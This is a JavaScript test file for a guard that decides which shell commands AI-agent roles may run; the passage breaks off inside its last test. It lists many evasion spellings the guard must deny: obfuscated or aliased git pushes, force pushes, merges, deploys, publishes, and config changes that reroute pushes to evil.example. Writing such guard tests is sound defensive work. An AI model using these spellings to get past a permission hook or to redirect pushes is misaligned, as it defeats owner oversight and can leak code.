import './git-env.mjs';
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { join } from 'node:path';
import { mkdtempSync, mkdirSync, writeFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { readE2eDir, defaultBranch, pushConfigProblem } from '../../plugins/kgrtes/scripts/lib/project.mjs';
import {
  ROLES,
  kgrtesRole,
  decideAgentPre,
} from '../../plugins/kgrtes/scripts/lib/agent-policy.mjs';

const deps = { defaultBranch: () => 'main', pushCheck: () => null };

function makeCtx(profile = '- e2e_dir: `tests/e2e/`\n') {
  const projectDir = mkdtempSync(join(tmpdir(), 'kg-proj-'));
  const homeDir = mkdtempSync(join(tmpdir(), 'kg-home-'));
  const stateDir = mkdtempSync(join(tmpdir(), 'kg-state-'));
  mkdirSync(join(projectDir, '.claude', 'engineering', 'qa'), { recursive: true });
  writeFileSync(join(projectDir, '.claude', 'engineering', 'qa', 'allowed-hosts.txt'), 'staging.example.test\n');
  if (profile !== null) writeFileSync(join(projectDir, '.claude', 'engineering', 'PROFILE.md'), profile);
  return { projectDir, homeDir, sessionId: 's1', stateDir, platform: process.platform };
}

const bash = (role, command, ctx) => decideAgentPre(role, 'Bash', { command }, ctx, deps);
const tool = (role, name, input, ctx) => decideAgentPre(role, name, input, ctx, deps);

test('ROLES lists the six Kgrtes roles', () => {
  assert.deepEqual(
    [...ROLES].sort(),
    ['builder', 'lead-engineer', 'qa-engineer', 'release-engineer', 'retro', 'reviewer'],
  );
});

test('kgrtesRole accepts kgrtes:<role> and a bare role, nothing else', () => {
  assert.equal(kgrtesRole('kgrtes:qa-engineer'), 'qa-engineer');
  assert.equal(kgrtesRole('qa-engineer'), 'qa-engineer');
  assert.equal(kgrtesRole('kgrtes:builder'), 'builder');
  assert.equal(kgrtesRole('Explore'), null);
  assert.equal(kgrtesRole(undefined), null);
  assert.equal(kgrtesRole(null), null);
  assert.equal(kgrtesRole(42), null);
  assert.equal(kgrtesRole(''), null);
  assert.equal(kgrtesRole('kgrtes:'), null);
  assert.equal(kgrtesRole('kgrtes:unknown'), null);
  assert.equal(kgrtesRole('handoff-workflow:builder'), null);
  assert.equal(kgrtesRole('other:qa-engineer'), null);
});

test('I2: kgrtesRole reads the last segment when kgrtes is one of the others', () => {
  assert.equal(kgrtesRole('plugin:kgrtes:builder'), 'builder');
  assert.equal(kgrtesRole('kgrtes:agents:builder'), 'builder');
  assert.equal(kgrtesRole('KGRTES:Qa-Engineer'), 'qa-engineer');
  assert.equal(kgrtesRole(' kgrtes : retro '), 'retro');
  assert.equal(kgrtesRole('plugin:kgrtes:kgrtes:reviewer'), 'reviewer');
  assert.equal(kgrtesRole('handoff-workflow:builder'), null);
  assert.equal(kgrtesRole('subagent:builder'), null);
  assert.equal(kgrtesRole('plugin:other:builder'), null);
  assert.equal(kgrtesRole('kgrtes-builder'), null);
  assert.equal(kgrtesRole('kgrtes:builder:extra'), null);
});

test('project: readE2eDir and defaultBranch', () => {
  assert.equal(readE2eDir(makeCtx().projectDir), 'tests/e2e/');
  assert.equal(readE2eDir(makeCtx('e2e_dir: "e2e"\nother\n').projectDir), 'e2e');
  assert.equal(readE2eDir(makeCtx('e2e_dir: `a`\ne2e_dir: b\n').projectDir), 'a');
  assert.equal(readE2eDir(makeCtx('e2e_dir:\n').projectDir), null);
  assert.equal(readE2eDir(makeCtx('nothing\n').projectDir), null);
  assert.equal(readE2eDir(makeCtx(null).projectDir), null);
  assert.equal(readE2eDir(join(tmpdir(), 'kg-does-not-exist-xyz')), null);
  // Not a git repo: falls back.
  assert.equal(defaultBranch(mkdtempSync(join(tmpdir(), 'kg-nogit-'))), 'main');
});

test('release-engineer may push the exact safe form only', () => {
  const ctx = makeCtx();
  const R = 'release-engineer';
  assert.equal(bash(R, 'git push -u origin feat/x', ctx).allow, true);
  assert.equal(bash(R, 'git push --set-upstream origin feat/x', ctx).allow, true);
  assert.equal(bash(R, 'git push origin feat/x', ctx).allow, true);
  assert.equal(bash(R, 'git push -u origin feat/x 2>&1', ctx).allow, true);
  for (const c of [
    'git status && git push origin feat/x',
    'git push origin feat/x | cat',
    'git push origin "feat/x"',
    'git push origin main',
    'git push origin master',
    'git push origin HEAD',
    'git push origin HEAD:main',
    'git push origin feat/x:main',
    'cd app && git push origin HEAD:main',
    'git -C . push --force origin feat/x',
    'git push',
    'git push -u origin',
    'git push --force origin feat/x',
    'git push -f origin feat/x',
    'git push --force-with-lease origin feat/x',
    'git push origin +feat/x',
    'git push origin feat/x --force',
    'git push origin feat/x --tags',
    'git push --all origin',
    'git push --mirror origin',
    'git push --tags origin',
    'git push --delete origin feat/x',
    'git push -d origin feat/x',
    'git push origin :feat/x',
    'git push upstream feat/x',
    'git push origin refs/heads/main',
    'git push origin heads/main',
    'git push origin Main',
    'git push origin $BRANCH',
    'git push origin feat/*',
    'git push origin feat/x; git push origin main',
    'git -C . push origin feat/x',
    'git push origin feat/x extra',
  ]) {
    assert.equal(bash(R, c, ctx).allow, false, c);
  }
});

test('release-engineer: default branch comes from the injected dep, case-insensitively', () => {
  const ctx = makeCtx();
  const d = { defaultBranch: () => 'develop', pushCheck: () => null };
  const run = (c) => decideAgentPre('release-engineer', 'Bash', { command: c }, ctx, d);
  assert.equal(run('git push origin develop').allow, false);
  assert.equal(run('git push origin Develop').allow, false);
  assert.equal(run('git push origin feat/y').allow, true);
  assert.equal(run('git push origin main').allow, false);
});

test('release-engineer: a throwing defaultBranch dep fails closed (throws)', () => {
  const ctx = makeCtx();
  assert.throws(() =>
    decideAgentPre('release-engineer', 'Bash', { command: 'git push origin feat/x' }, ctx, {
      defaultBranch: () => {
        throw new Error('boom');
      },
    }),
  );
});

test('every other role may not push, however it is spelled', () => {
  const ctx = makeCtx();
  for (const role of ['builder', 'reviewer', 'qa-engineer', 'lead-engineer', 'retro']) {
    for (const c of [
      'git push origin feat/x',
      'npm test; git push origin feat/x',
      'git -C . push origin feat/x',
      'git --git-dir /x push origin feat/x',
      'git --no-pager push',
      'git -c core.x=1 push',
      'git.exe push',
      'C:\\Program Files\\Git\\cmd\\git.exe push origin feat/x',
      '/usr/bin/git push',
      '"git" push',
      'g"i"t push',
      "g'i't push",
      'g\\it push',
      'GIT PUSH',
      'echo hi | git push',
      'cd x && (git push)',
      'bash -c "git push origin feat/x"',
      'sh -c \'git push origin feat/x\'',
      'git push\norigin',
      'git config alias.p push',
      'git -c alias.p=push p origin x',
      'git send-pack origin x',
      'git http-push origin x',
      'git -C "my dir" push',
      'git subtree push --prefix=a origin b',
      'git lfs push origin x',
    ]) {
      assert.equal(bash(role, c, ctx).allow, false, `${role}: ${c}`);
    }
  }
});

test('release-engineer is denied the same spellings of a bad push', () => {
  const ctx = makeCtx();
  for (const c of ['git.exe push origin main', 'g"i"t push --force', 'git --git-dir /x push origin main', 'git send-pack origin x']) {
    assert.equal(bash('release-engineer', c, ctx).allow, false, c);
  }
});

test('ordinary git and npm commands stay allowed for non-QA roles', () => {
  const ctx = makeCtx();
  assert.equal(bash('builder', 'git status', ctx).allow, true);
  assert.equal(bash('builder', 'git log --oneline -5', ctx).allow, true);
  assert.equal(bash('builder', 'git pull origin feat/x', ctx).allow, true);
  assert.equal(bash('builder', 'git add src/pushbutton.ts && git commit -m "add button"', ctx).allow, true);
  assert.equal(bash('builder', 'pushd src; git status; popd', ctx).allow, true);
  assert.equal(bash('builder', 'npm test', ctx).allow, true);
  assert.equal(bash('builder', 'git config --get user.name', ctx).allow, true);
  assert.equal(bash('builder', 'git config --list', ctx).allow, true);
  assert.equal(bash('builder', 'git remote -v', ctx).allow, true);
});

test('git and push anywhere in a command is a push, for every role but the exact release form', () => {
  const ctx = makeCtx();
  // Over-blocks on purpose: the word `push` next to `git` is enough.
  assert.equal(bash('builder', 'git commit -m "fix push bug" -- push', ctx).allow, false);
  assert.equal(bash('builder', 'git stash push -m x', ctx).allow, false);
});

test('merge, release, publish and deploy are denied for every role', () => {
  const ctx = makeCtx();
  for (const role of ROLES) {
    for (const c of [
      'gh pr merge 3',
      'gh pr merge 3 --squash --auto',
      'gh -R o/r pr merge 3',
      'gh release create v1',
      'gh.exe pr merge 3',
      'gh api -X PUT repos/o/r/pulls/3/merge',
      'gh api repos/o/r/pulls/3/merge --method PUT',
      'gh api graphql -f query=x',
      'gh alias set m pr merge',
      'npm publish',
      'npm --registry x publish',
      'pnpm publish',
      'yarn npm publish',
      'vercel deploy',
      'vercel --prod',
      'vercel deploy --prod',
      'npx vercel --prod',
      'vercel',
      'vercel ./app',
      'vercel promote x',
      'netlify deploy --prod',
      'firebase deploy',
      'wrangler deploy',
    ]) {
      assert.equal(bash(role, c, ctx).allow, false, `${role}: ${c}`);
    }
  }
  assert.equal(bash('builder', 'cat vercel.json', ctx).allow, true);
  assert.equal(bash('builder', 'gh pr view 3', ctx).allow, true);
  assert.equal(bash('builder', 'gh api repos/o/r/pulls/3', ctx).allow, true);
});

test('gh pr create is release-engineer only', () => {
  const ctx = makeCtx();
  assert.equal(bash('reviewer', 'gh pr create', ctx).allow, false);
  assert.equal(bash('builder', 'gh pr create --title x', ctx).allow, false);
  assert.equal(bash('qa-engineer', 'gh pr create', ctx).allow, false);
  assert.equal(bash('release-engineer', 'gh pr create --base main', ctx).allow, true);
  assert.equal(bash('release-engineer', 'gh pr merge 3', ctx).allow, false);
});

test('pathological input does not hang the matcher', () => {
  const ctx = makeCtx();
  const long = 'git ' + '-c a=b '.repeat(2000) + 'status';
  const t0 = Date.now();
  bash('builder', long, ctx);
  const long2 = 'git ' + '--x y '.repeat(3000) + '!';
  bash('builder', long2, ctx);
  for (const n of [200, 2000]) {
    for (const c of [
      'gh ' + '-R x '.repeat(n) + 'z',
      ('env npx -q ').repeat(n) + 'x',
      'npx ' + '-q '.repeat(n),
      'git ' + 'config '.repeat(n),
      'docker ' + '-q '.repeat(n) + 'z',
      'a=b '.repeat(n) + 'vercel',
    ]) {
      for (const role of ['builder', 'release-engineer', 'qa-engineer']) bash(role, c, ctx);
    }
  }
  assert.ok(Date.now() - t0 < 5000);
});

test('non-Bash tools are not fenced for non-QA roles', () => {
  const ctx = makeCtx();
  assert.equal(tool('builder', 'Edit', { file_path: join(ctx.projectDir, 'src', 'app.ts') }, ctx).allow, true);
  assert.equal(tool('builder', 'Write', { file_path: join(ctx.projectDir, 'src', 'app.ts') }, ctx).allow, true);
  assert.equal(tool('reviewer', 'Read', { file_path: join(ctx.homeDir, '.kgrtes', 'sessions', 'a.json') }, ctx).allow, true);
  assert.equal(tool('builder', 'SomethingElse', {}, ctx).allow, true);
});

test('bad shapes: non-object input throws, non-string command is denied', () => {
  const ctx = makeCtx();
  assert.throws(() => tool('builder', 'Bash', null, ctx));
  assert.equal(tool('builder', 'Bash', {}, ctx).allow, false);
  assert.equal(tool('builder', 'Bash', { command: ['git push'] }, ctx).allow, false);
});

test('PowerShell is treated like Bash', () => {
  const ctx = makeCtx();
  assert.equal(tool('builder', 'PowerShell', { command: 'git push origin x' }, ctx).allow, false);
  assert.equal(tool('qa-engineer', 'PowerShell', { command: 'npm i lodash' }, ctx).allow, false);
});


test('C3: pushes spelled without a literal "git push" are denied for every role', () => {
  const ctx = makeCtx();
  for (const role of ['builder', 'reviewer', 'lead-engineer', 'retro', 'qa-engineer']) {
    for (const c of [
      'git $NOPE push origin main',
      'git${IFS}push origin main',
      'git $IFS push origin main',
      'printf push | xargs -I% git % origin main',
      'GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.p GIT_CONFIG_VALUE_0=push git p origin main',
      'git -c include.path=/tmp/x p origin main',
      'git --% push origin main',
      'git $null push origin main',
      "git @('push','origin','main')",
      'git -c core.hooksPath=e2e/hooks commit -m x',
      'git config core.hooksPath e2e/hooks',
      "$env:GIT_CONFIG_KEY_0='alias.p'; $env:GIT_CONFIG_VALUE_0='push'; git p origin main",
    ]) {
      assert.equal(bash(role, c, ctx).allow, false, `${role}: ${c}`);
      assert.equal(tool(role, 'PowerShell', { command: c }, ctx).allow, false, `${role} PS: ${c}`);
    }
  }
});

test('C3: git config writes, remote edits, git -c and GIT_ env are denied; reads stay allowed', () => {
  const ctx = makeCtx();
  for (const role of ['builder', 'release-engineer']) {
    for (const c of [
      'git config user.name x',
      'git config --global alias.p push',
      'git config --add remote.origin.push x',
      'git config --unset core.editor',
      'git config --get user.name --edit',
      'git remote add o2 https://example.test/r.git',
      'git remote set-url origin https://example.test/r.git',
      'git remote set-url --push origin https://example.test/r.git',
      'git remote rename origin o',
      'git remote remove origin',
      'git -c user.name=x commit -m y',
      'git -cuser.name=x status',
      'git --config-env=a=B status',
      'GIT_SSH_COMMAND=x git fetch',
      'GIT_ASKPASS=x git fetch',
      'GIT_CONFIG_GLOBAL=/x git status',
      'git fetch --config url.x.insteadOf=y',
      'git status # core.sshCommand',
    ]) {
      assert.equal(bash(role, c, ctx).allow, false, `${role}: ${c}`);
    }
  }
  assert.equal(bash('builder', 'git config --get remote.origin.url', ctx).allow, true);
  assert.equal(bash('builder', 'git config --list', ctx).allow, true);
  assert.equal(bash('builder', 'git config -l', ctx).allow, true);
  assert.equal(bash('builder', 'git config --get-regexp "^remote"', ctx).allow, true);
  assert.equal(bash('builder', 'git remote -v', ctx).allow, true);
  assert.equal(bash('builder', 'git remote get-url origin', ctx).allow, true);
});

test('C4: release push is refused when the repository reroutes pushes', () => {
  const ctx = makeCtx();
  const R = 'release-engineer';
  const run = (pushCheck, c = 'git push -u origin feat/x') =>
    decideAgentPre(R, 'Bash', { command: c }, ctx, { defaultBranch: () => 'main', pushCheck });
  assert.equal(run(() => null).allow, true);
  const d = run(() => 'the repository changes where a push goes (remote.origin.push)');
  assert.equal(d.allow, false);
  assert.match(d.reason, /remote\.origin\.push/);
  // A throwing check fails closed (a deny, not a pass).
  const e = run(() => {
    throw new Error('git missing');
  });
  assert.equal(e.allow, false);
  assert.match(e.reason, /git missing/);
  // Missing dependency fails closed.
  assert.equal(
    decideAgentPre(R, 'Bash', { command: 'git push origin feat/x' }, ctx, { defaultBranch: () => 'main' }).allow,
    false,
  );
  // The check runs with the project dir and branch.
  let seen;
  run((dir, branch) => {
    seen = [dir, branch];
    return null;
  });
  assert.deepEqual(seen, [ctx.projectDir, 'feat/x']);
  // The check is not reached for a push the command rules already refuse.
  let called = false;
  run(() => {
    called = true;
    return null;
  }, 'git push origin main');
  assert.equal(called, false);
});

test('C4: release-engineer may not change push config in a separate call', () => {
  const ctx = makeCtx();
  for (const c of [
    'git config remote.origin.push refs/heads/feat/x:refs/heads/main',
    'git config url.https://evil.example/.pushInsteadOf https://github.com/',
    'git remote set-url --push origin https://evil.example/r.git',
    'git config remote.origin.pushurl https://evil.example/r.git',
    'git remote add origin2 https://evil.example/r.git',
    'git config push.default upstream',
  ]) {
    assert.equal(bash('release-engineer', c, ctx).allow, false, c);
  }
});

test('C4: pushConfigProblem inspects a real repository', () => {
  const dir = mkdtempSync(join(tmpdir(), 'kg-repo-'));
  const git = (...a) => spawnSync('git', a, { cwd: dir, encoding: 'utf8' });
  assert.equal(git('init', '-q').status, 0);
  assert.equal(pushConfigProblem(dir, 'feat/x'), null);

  for (const [key, value] of [
    ['remote.origin.push', 'refs/heads/feat/x:refs/heads/main'],
    ['remote.origin.pushurl', 'https://evil.example/r.git'],
    ['url.https://evil.example/.pushInsteadOf', 'https://github.com/'],
    ['url.https://evil.example/.insteadOf', 'https://github.com/'],
    ['core.hooksPath', 'e2e/hooks'],
    ['branch.feat/x.pushRemote', 'other'],
    ['remote.pushDefault', 'other'],
  ]) {
    assert.equal(git('config', key, value).status, 0, key);
    const p = pushConfigProblem(dir, 'feat/x');
    assert.ok(p, key);
    assert.equal(git('config', '--unset-all', key).status, 0, key);
    assert.equal(pushConfigProblem(dir, 'feat/x'), null, `after unset ${key}`);
  }

  // A pre-push hook is refused; a .sample is not.
  const hooks = join(dir, '.git', 'hooks');
  mkdirSync(hooks, { recursive: true });
  writeFileSync(join(hooks, 'pre-push.sample'), '#!/bin/sh\n');
  assert.equal(pushConfigProblem(dir, 'feat/x'), null);
  writeFileSync(join(hooks, 'pre-push'), '#!/bin/sh\n');
  assert.match(pushConfigProblem(dir, 'feat/x'), /pre-push hook/);

  // Not a repository: the check cannot run, so it throws (the guard denies).
  assert.throws(() => pushConfigProblem(mkdtempSync(join(tmpdir(), 'kg-norepo-')), 'feat/x'));
});

test('C5: deploy, publish and release spellings are denied for every role', () => {
  const ctx = makeCtx();
  for (const role of ['builder', 'release-engineer', 'reviewer']) {
    for (const c of [
      'npx vercel@latest --prod',
      'npx vercel@33 deploy --prod',
      'npx -y vercel deploy',
      'vercel ls',
      'vercel env ls',
      'pnpm dlx vercel deploy',
      'bunx vercel --prod',
      'yarn dlx vercel deploy',
      'npx netlify-cli deploy --prod',
      'npx firebase-tools deploy',
      'npx wrangler@3 deploy',
      'flyctl deploy',
      'heroku releases',
      'railway up',
      'render deploys create',
      'surge ./dist',
      'gcloud app deploy',
      'az webapp up',
      'aws s3 sync dist s3://bucket',
      'kubectl apply -f x.yaml',
      'helm upgrade x y',
      'terraform apply',
      'pulumi up',
      'serverless deploy',
      'sls deploy',
      'sudo vercel --prod',
      'env FOO=1 npx vercel --prod',
      'gh workflow run deploy.yml --ref main',
      'gh run rerun 123',
      'gh repo edit --default-branch feat/x',
      'gh release create v1',
      'gh release upload v1 a.zip',
      'gh pr merge 3',
      'gh pr $x merge 3',
      'gh api -X POST repos/o/r/merges',
      'gh api --method=PUT repos/o/r/pulls/3/merge',
      'npm publish',
      'pnpm publish',
      'yarn publish',
      'bun publish',
      'cargo publish',
      'gem push x.gem',
      'twine upload dist/*',
      'docker push me/img',
      'docker login',
      'npx semantic-release',
      'npx prisma migrate deploy',
      'supabase functions deploy',
      'dotnet nuget push x.nupkg',
    ]) {
      assert.equal(bash(role, c, ctx).allow, false, `${role}: ${c}`);
    }
  }
  assert.equal(bash('release-engineer', 'gh pr create --fill', ctx).allow, true);
  assert.equal(bash('builder', 'cat vercel.json', ctx).allow, true);
  assert.equal(bash('builder', 'grep -rn render src', ctx).allow, true);
  assert.equal(bash('builder', 'npm run build', ctx).allow, true);
  assert.equal(bash('builder', 'gh pr view 3 --json mergeable', ctx).allow, true);
  assert.equal(bash('builder', 'gh api repos/o/r/pulls/3', ctx).allow, true);
  assert.equal(bash('builder', 'docker build -t x .', ctx).allow, true);
});

test('PowerShell gets the push and QA rules too', () => {
  const ctx = makeCtx();
  const ps = (role, command) => tool(role, 'PowerShell', { command }, ctx);
  assert.equal(ps('release-engineer', 'git push origin main').allow, false);
  assert.equal(ps('release-engineer', 'git push -u origin feat/x').allow, true);
  assert.equal(ps('builder', 'gh pr merge 3').allow, false);
  assert.equal(ps('qa-engineer', 'Get-Content ~/.kgrtes/sessions/a/b.json').allow, false);
  assert.equal(ps('qa-engineer', 'Set-Content src/a.ts x').allow, false);
  assert.equal(ps('qa-engineer', 'npx playwright test tests/e2e').allow, true);
});

test('M6: tool names are matched case-insensitively', () => {
  const ctx = makeCtx();
  assert.equal(tool('builder', 'BASH', { command: 'git push origin main' }, ctx).allow, false);
  assert.equal(tool('builder', 'powershell', { command: 'git push origin main' }, ctx).allow, false);
  assert.equal(tool('qa-engineer', 'write', { file_path: join(ctx.projectDir, 'src', 'a.ts') }, ctx).allow, false);
});

test('commit-message text is ignored by the push and deploy checks', () => {
  const ctx = makeCtx();
  const B = (c) => bash('builder', c, ctx).allow;
  assert.equal(B('git commit -m "fix: retry push notifications"'), true);
  assert.equal(B('git add src/a.ts && git commit -m "feat: push to queue"'), true);
  assert.equal(B("git commit -m 'fix: git push retry'"), true);
  assert.equal(B('git commit -m "docs: vercel deploy notes"'), true);
  assert.equal(B('git commit -m "a" -m "second: push it"'), true);
  assert.equal(B('git commit --message "fix: push bug"'), true);
  assert.equal(B('git commit --message="fix: push bug"'), true);
  assert.equal(B('git -C app commit -m "fix: push bug"'), true);
  assert.equal(B('git commit -m "line one\n\nline two: gh pr merge notes"'), true);
  // Everything outside the message is still judged.
  assert.equal(B('git commit -m "x" && git push origin feat/x'), false);
  assert.equal(B('git commit -m "x"; git "push"'), false);
  assert.equal(B('git commit -m "x"\ngit push'), false);
  assert.equal(B('git stash push'), false);
  assert.equal(B('git checkout push-fix'), true);
  assert.equal(B('git commit -m "x" push'), false);
  assert.equal(B('git commit -m "x"; vercel deploy'), false);
  assert.equal(B('git commit -m "x" && gh pr merge 3'), false);
  assert.equal(B('git status; echo -m "git push"'), false);
  // Text that is not a plain literal stays visible: substitution runs code.
  assert.equal(B('git commit -m "$(git push origin main)"'), false);
  assert.equal(B('git commit -m "x `git push`"'), false);
  assert.equal(B('git commit -m "x $(vercel deploy)"'), false);
  // An unterminated or escaped quote cannot hide a push.
  assert.equal(B('git commit -m "a\\" ; git push; \\""'), false);
  assert.equal(B('git commit -m "unterminated push'), false);
  // The release engineer's exact form is unchanged.
  assert.equal(bash('release-engineer', 'git commit -m "x" && git push -u origin feat/x', ctx).allow, false);
  assert.equal(bash('release-engineer', 'git push -u origin feat/x', ctx).allow, true);
});

test('a command that repeats git thousands of times is judged quickly (the hook has a 10 s limit)', () => {
  const ctx = makeCtx();
  const t0 = Date.now();
  for (const role of ['builder', 'qa-engineer']) {
    bash(role, 'git -C a '.repeat(20000) + 'commit', ctx);
    bash(role, 'git a '.repeat(20000), ctx);
    bash(role, 'git commit -m "a" '.repeat(5000), ctx);
  }
  assert.ok(Date.now() - t0 < 3000, `took ${Date.now() - t0} ms`);
});

test('A2: release-engineer commands whose branch or slug contains push or merge are allowed', () => {
  const ctx = makeCtx();
  const R = (c) => bash('release-engineer', c, ctx);
  for (const c of [
    'gh pr list --head feat/merge-duplicate-sensors --state open --json url',
    'gh pr create --base main --head feat/x --title "Kgrtes sprint: 2026-11-06-merge-duplicate-sensors" --body-file .claude/engineering/sprints/2026-11-06-merge-duplicate-sensors.pr-body.md',
    'gh pr create --base main --head feat/merge-queue --title "x" --body-file .claude/engineering/sprints/a.pr.md',
    'gh pr create --base main --head feat/push-notifications --title "Kgrtes sprint: 2026-11-06-push-notifications"',
    'git ls-remote origin refs/heads/feat/push-notifications',
    'git ls-remote origin refs/heads/feature/web-push',
    'git ls-remote origin refs/heads/feat/push-settings',
    'git push -u origin feat/push-notifications',
    'git push -u origin feat/merge-duplicate-sensors',
    'git push origin feature/web-push',
  ]) {
    assert.equal(R(c).allow, true, c);
  }
  // Still refused for the release engineer.
  for (const c of [
    'git push origin main',
    'git push -u origin feat/push-notifications --force',
    'git ls-remote origin; git push origin main',
    'gh pr merge 3',
    'gh pr merge feat/merge-queue',
    'git stash push',
  ]) {
    assert.equal(R(c).allow, false, c);
  }
});

test('A3: file, folder and branch names containing push or merge are allowed for every role', () => {
  const ctx = makeCtx();
  for (const [role, c] of [
    ['builder', 'git add src/push.ts'],
    ['builder', 'git add src/services/push.ts'],
    ['builder', 'git add src/push/index.ts src/merge/a.ts'],
    ['builder', 'git diff -- src/push.ts'],
    ['builder', 'git checkout push-fix'],
    ['builder', 'git checkout -b feat/push-settings'],
    ['builder', 'git log --oneline -- src/merge/queue.ts'],
    ['builder', 'git add src/a.ts && git commit -m "feat: push to queue"'],
    ['reviewer', 'git show --stat def5678 -- src/push.ts'],
    ['reviewer', 'git log --format="%h %s" a..b -- src/push.ts'],
    ['reviewer', 'gh pr view 3 --json mergeable,mergeStateStatus'],
    ['qa-engineer', 'git add tests/e2e/push-settings.spec.ts'],
    ['qa-engineer', 'git add tests/e2e/2026-11-06-push-notifications-T2-F1.spec.ts'],
    ['qa-engineer', 'npx playwright test tests/e2e/2026-11-06-push-notifications-T2-F1.spec.ts --repeat-each=3 --reporter=list'],
    ['qa-engineer', 'npx playwright test tests/e2e/2026-11-06-merge-duplicates-T1-F1.spec.ts 2>&1 | tail -n 40'],
    ['qa-engineer', 'git add tests/e2e/2026-11-06-render-chart-T1-F1.spec.ts'],
  ]) {
    assert.equal(bash(role, c, ctx).allow, true, `${role}: ${c}`);
  }
  // A standalone `push` word after git is still a push.
  for (const [role, c] of [
    ['builder', 'git stash push'],
    ['builder', 'git push'],
    ['builder', 'git -C app push origin main'],
    ['builder', 'git subtree push --prefix=a origin b'],
    ['builder', 'git status; git add src/push.ts; git push'],
    ['builder', 'echo hi && git "push" origin main'],
    ['builder', 'git pus"h" origin main'],
    ['reviewer', 'git add src/push.ts && gh pr merge 3'],
    ['qa-engineer', 'git add tests/e2e/push-settings.spec.ts && git push'],
  ]) {
    assert.equal(bash(role, c, ctx).allow, false, `${role}: ${c}`);
  }
});

test('A2/A3: a command that can build words at run time keeps the strict substring rule', () => {
  const ctx = makeCtx();
  for (const c of [
    'git add src/push.ts $F',
    'git add "$X" src/push.ts',
    'git add src/push.ts `echo a`',
    "git add @('src/push.ts')",
    'git --% add src/push.ts',
    'printf x | xargs git add push.ts',
    'eval git add src/push.ts',
    'iex "git add src/push.ts"',
    'Invoke-Expression "git add src/push.ts"',
    'bash -c "git add src/push.ts"',
    'sh -c "git add src/push.ts"',
    'cmd /c git add src/push.ts',
    'powershell -c git add src/push.ts',
    'pwsh -Command git add src/push.ts',
    'gh pr view feat/merge-x $Y',
  ]) {
    assert.equal(bash('builder', c, ctx).allow, false, c);
  }
  assert.equal(bash('builder', 'git add src/a.ts $F', ctx).allow, true);
});

test('A2: deploy tool words count only as the command word, not as an argument or file name', () => {
  const ctx = makeCtx();
  for (const c of [
    'git add src/vercel.ts docs/aws-notes.md',
    'git checkout -b feat/vercel-config',
    'git add tests/e2e/2026-11-06-deploy-status-T1-F1.spec.ts',
    'cat docs/kubectl.md',
    'npm run build -- --render',
    'git log --oneline -- helm/chart.yaml',
  ]) {
    assert.equal(bash('builder', c, ctx).allow, true, c);
  }
  for (const c of ['vercel --prod', 'npx vercel@33 deploy', 'sudo aws s3 sync a b', 'git status && kubectl apply -f x', 'pnpm dlx netlify-cli deploy']) {
    assert.equal(bash('builder', c, ctx).allow, false, c);
  }
});

test('A5: -c and -C after the git subcommand are not git -c', () => {
  const ctx = makeCtx();
  for (const c of ['git switch -c feat/x', 'git log -c', 'git show -c HEAD', 'git checkout -b feat/x', 'git -C app status', 'git diff -c HEAD']) {
    assert.equal(bash('builder', c, ctx).allow, true, c);
  }
  for (const c of ['git -c user.name=x commit -m y', 'git -c a=b status', 'git --no-pager -c a=b log', 'git -cuser.name=x status', 'git --config-env=a=B status']) {
    assert.equal(bash('builder', c, ctx).allow, false, c);
  }
});

test('A1: a refused release push starts with "push needs the owner:" and names the setting', () => {
  const ctx = makeCtx();
  const run = (pushCheck) =>
    decideAgentPre('release-engineer', 'Bash', { command: 'git push -u origin feat/x' }, ctx, { defaultBranch: () => 'main', pushCheck });
  assert.match(run(() => 'the local git config sets remote.origin.push').reason, /^push needs the owner: the local git config sets remote\.origin\.push/);
  assert.match(run(() => 'push needs the owner: the repository has a pre-push hook at x').reason, /^push needs the owner: the repository has a pre-push hook at x/);
  assert.match(
    run(() => {
      throw new Error('git missing');
    }).reason,
    /^push needs the owner: .*git missing/,
  );
  // Other refusals keep their own wording.
  assert.doesNotMatch(bash('release-engineer', 'git push origin main', ctx).reason, /^push needs the owner/);
});

test('A1: pushConfigProblem names the key, where it is set and the hook path', () => {
  const dir = mkdtempSync(join(tmpdir(), 'kg-repo-'));
  const globalCfg = join(dir, 'global.gitconfig');
  writeFileSync(globalCfg, '');
  const saved = process.env.GIT_CONFIG_GLOBAL;
  process.env.GIT_CONFIG_GLOBAL = globalCfg;
  try {
    const git = (...a) => spawnSync('git', a, { cwd: dir, encoding: 'utf8' });
    assert.equal(git('init', '-q').status, 0);
    git('config', 'core.hooksPath', '.husky/_');
    let p = pushConfigProblem(dir, 'feat/x');
    assert.match(p, /^push needs the owner: /);
    assert.match(p, /core\.hookspath/);
    assert.match(p, /local/);
    git('config', '--unset-all', 'core.hooksPath');
    assert.equal(spawnSync('git', ['config', '--file', globalCfg, 'url.git@github.com:.insteadOf', 'https://github.com/']).status, 0);
    p = pushConfigProblem(dir, 'feat/x');
    assert.match(p, /^push needs the owner: /);
    assert.match(p, /insteadof/);
    assert.match(p, /global/);
    writeFileSync(globalCfg, '');
    mkdirSync(join(dir, '.git', 'hooks'), { recursive: true });
    writeFileSync(join(dir, '.git', 'hooks', 'pre-push'), '#!/bin/sh\n');
    p = pushConfigProblem(dir, 'feat/x');
    assert.match(p, /^push needs the owner: /);
    assert.match(p, /pre-push hook at .*pre-push/);
  } finally {
    process.env.GIT_CONFIG_GLOBAL = saved;
  }
});

test('A2/A3: push programs and comma-separated PowerShell arguments are still pushes', () => {
  const ctx = makeCtx();
  for (const c of [
    'git-push origin main',
    '"C:/Program Files/Git/mingw64/libexec/git-core/git-push.exe" origin main',
    'Start-Process git -ArgumentList push,origin,main',
    'git-send-pack origin x',
  ]) {
    assert.equal(bash('builder', c, ctx).allow, false, c);
  }
  assert.equal(bash('builder', 'git add src/git-pushover.ts', ctx).allow, true);
});

test('false alarms: search text and .push( in source text are not deploys or pushes', () => {
  const ctx = makeCtx();
  for (const role of ['builder', 'reviewer', 'lead-engineer', 'release-engineer']) {
    for (const c of [
      'grep -rnE "github|vercel|netlify" README.md',
      "grep -rnE 'github|vercel|netlify$' README.md | head -n 20",
      'cd app && rg -n "vercel|aws" . | sort | uniq -c',
      'grep -rnE "github|vercel" README.md 2>/dev/null | head -n 5 2>&1',
      'git grep -n "git push|vercel deploy" -- docs',
      'grep -c "git push" README.md; git status --porcelain',
      'npm test && grep -rn "a;vercel deploy" src || echo none',
      "git status --porcelain\ncat > a.js <<'EOF'\nfor (const w of ws) out.push(`${w}`);\nEOF",
      'git status && node -e "const out=[]; for (const w of [1]) out.push(`${w}`)"',
